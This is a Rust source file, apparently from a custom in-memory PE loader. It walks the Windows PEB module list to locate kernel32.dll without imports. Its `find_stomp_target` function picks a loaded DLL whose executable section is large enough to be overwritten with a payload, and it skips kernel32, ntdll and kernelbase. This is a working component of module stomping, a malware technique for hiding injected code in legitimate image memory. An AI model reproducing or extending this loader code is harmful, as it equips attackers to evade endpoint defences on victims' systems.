// peb_walk.rs — Find kernel32.dll base via PEB InLoadOrderModuleList.
//
// x64 offsets (stable since Windows Vista):
//   GS:[0x60]          → *PEB
//   PEB  + 0x18        → *PEB_LDR_DATA
//   LDR  + 0x10        → InLoadOrderModuleList LIST_ENTRY (head sentinel)
//   LDR_DATA_TABLE_ENTRY layout (InLoadOrderLinks at offset 0):
//     +0x00  InLoadOrderLinks.Flink  *mut LDTE
//     +0x30  DllBase                 *mut u8
//     +0x58  BaseDllName.Length      u16   (byte count, not char count)
//     +0x60  BaseDllName.Buffer      *const u16

use core::arch::asm;
use crate::loader::{pe_num_sections, pe_first_section};

const SCN_MEM_EXECUTE: u32 = 0x2000_0000;
const SCN_MEM_READ:    u32 = 0x4000_0000;

#[inline(always)]
unsafe fn get_peb() -> *mut u8 {
    let peb: *mut u8;
    asm!("mov {}, gs:[0x60]", out(reg) peb, options(nostack, nomem));
    peb
}

unsafe fn find_rx_section_size(module_base: *const u8) -> u32 {
    for i in 0..pe_num_sections(module_base) {
        let sec = pe_first_section(module_base).add(i as usize * 40);
        let chars = (sec.add(36) as *const u32).read_unaligned();

        if (chars & SCN_MEM_EXECUTE) != 0 && (chars & SCN_MEM_READ) != 0
        {
            return (sec.add(8) as *const u32).read_unaligned();
        }
    }
    0
}

unsafe fn is_denied(buf: *const u16, chars: usize) -> bool {
    if chars == 12 {    
        const KER: [u16; 12] = [
            b'k' as u16, b'e' as u16, b'r' as u16, b'n' as u16,
            b'e' as u16, b'l' as u16, b'3' as u16, b'2' as u16,
            b'.'  as u16, b'd' as u16, b'l' as u16, b'l' as u16,
        ];
        let mut i = 0;
        while i < 12 {
            let c = *buf.add(i);
            // Lowercase the character (A-Z → a-z)
            let cl = if c >= b'A' as u16 && c <= b'Z' as u16 { c + 0x20 } else { c };
            if cl != KER[i] { return false; }
            i += 1;
        }
        return true;
    }

    if chars == 9 {
        const ND: [u16; 9] = [
            b'n' as u16, b't' as u16, b'd' as u16, b'l' as u16,
            b'l' as u16, b'.'  as u16, b'd' as u16, b'l' as u16, 
            b'l' as u16,
        ];
        let mut i = 0;
        while i < 9 {
            let c = *buf.add(i);
            // Lowercase the character (A-Z → a-z)
            let cl = if c >= b'A' as u16 && c <= b'Z' as u16 { c + 0x20 } else { c };
            if cl != ND[i] { return false; }
            i += 1;
        }
        return true;
    }

    if chars == 14 {
        const KB: [u16; 14] = [
            b'k' as u16, b'e' as u16, b'r' as u16, b'n' as u16,
            b'e' as u16, b'l' as u16, b'b' as u16, b'a' as u16,
            b's'  as u16, b'e' as u16, b'.' as u16, b'd' as u16, 
            b'l' as u16, b'l' as u16,
        ];
        let mut i = 0;
        while i < 14 {
            let c = *buf.add(i);
            // Lowercase the character (A-Z → a-z)
            let cl = if c >= b'A' as u16 && c <= b'Z' as u16 { c + 0x20 } else { c };
            if cl != KB[i] { return false; }
            i += 1;
        }
        return true;
    }
    false
}

pub(crate) unsafe fn find_stomp_target(size_of_image: usize) -> *const u8 {
    let peb = get_peb();
    // PEB + 0x18 = *PEB_LDR_DATA
    let ldr = (peb.add(0x18) as *const *mut u8).read();
    // LDR + 0x10 = InLoadOrderModuleList head (LIST_ENTRY sentinel)
    let head = ldr.add(0x10) as *mut *mut u8;

    // Walk the circular doubly-linked list.  Each Flink points to the
    // InLoadOrderLinks field of the next LDR_DATA_TABLE_ENTRY, which is
    // at offset 0, so the Flink value IS the LDR_DATA_TABLE_ENTRY pointer.
    let mut entry = (*head) as *mut u8;

    while entry as *mut *mut u8 != head {
        // BaseDllName.Length (u16, in bytes) at entry + 0x58
        let name_bytes = (entry.add(0x58) as *const u16).read_unaligned() as usize;
        // BaseDllName.Buffer at entry + 0x60
        let name_buf   = (entry.add(0x60) as *const *const u16).read_unaligned();
        // DllBase at entry + 0x30
        let dll_base   = (entry.add(0x30) as *const *const u8).read_unaligned();

        // Length is in bytes; each UTF-16 char is 2 bytes
        let name_chars = name_bytes / 2;

        if !name_buf.is_null() && find_rx_section_size(dll_base) >= size_of_image as u32 && !is_denied(name_buf, name_chars) {
            return dll_base;
        }

        // Advance: InLoadOrderLinks.Flink is at offset 0
        entry = (*( entry as *const *mut u8 )) as *mut u8;
    }

    core::ptr::null()
}

/// Compare a UTF-16 buffer (length = `chars` UTF-16 code units)
/// against "kernel32.dll" case-insensitively.
#[inline(always)]
unsafe fn is_kernel32(buf: *const u16, chars: usize) -> bool {
    // "kernel32.dll" = 12 UTF-16 code units
    const NAME: [u16; 12] = [
        b'k' as u16, b'e' as u16, b'r' as u16, b'n' as u16,
        b'e' as u16, b'l' as u16, b'3' as u16, b'2' as u16,
        b'.'  as u16, b'd' as u16, b'l' as u16, b'l' as u16,
    ];
    if chars != 12 { return false; }
    let mut i = 0;
    while i < 12 {
        let c = *buf.add(i);
        // Lowercase the character (A-Z → a-z)
        let cl = if c >= b'A' as u16 && c <= b'Z' as u16 { c + 0x20 } else { c };
        if cl != NAME[i] { return false; }
        i += 1;
    }
    true
}

/// Return the base address of kernel32.dll, or null on failure.
#[inline(always)]
pub unsafe fn find_kernel32() -> *const u8 {
    let peb = get_peb();
    // PEB + 0x18 = *PEB_LDR_DATA
    let ldr = (peb.add(0x18) as *const *mut u8).read();
    // LDR + 0x10 = InLoadOrderModuleList head (LIST_ENTRY sentinel)
    let head = ldr.add(0x10) as *mut *mut u8;

    // Walk the circular doubly-linked list.  Each Flink points to the
    // InLoadOrderLinks field of the next LDR_DATA_TABLE_ENTRY, which is
    // at offset 0, so the Flink value IS the LDR_DATA_TABLE_ENTRY pointer.
    let mut entry = (*head) as *mut u8;

    while entry as *mut *mut u8 != head {
        // BaseDllName.Length (u16, in bytes) at entry + 0x58
        let name_bytes = (entry.add(0x58) as *const u16).read_unaligned() as usize;
        // BaseDllName.Buffer at entry + 0x60
        let name_buf   = (entry.add(0x60) as *const *const u16).read_unaligned();
        // DllBase at entry + 0x30
        let dll_base   = (entry.add(0x30) as *const *const u8).read_unaligned();

        // Length is in bytes; each UTF-16 char is 2 bytes
        let name_chars = name_bytes / 2;

        if !name_buf.is_null() && is_kernel32(name_buf, name_chars) {
            return dll_base;
        }

        // Advance: InLoadOrderLinks.Flink is at offset 0
        entry = (*( entry as *const *mut u8 )) as *mut u8;
    }

    core::ptr::null()
}
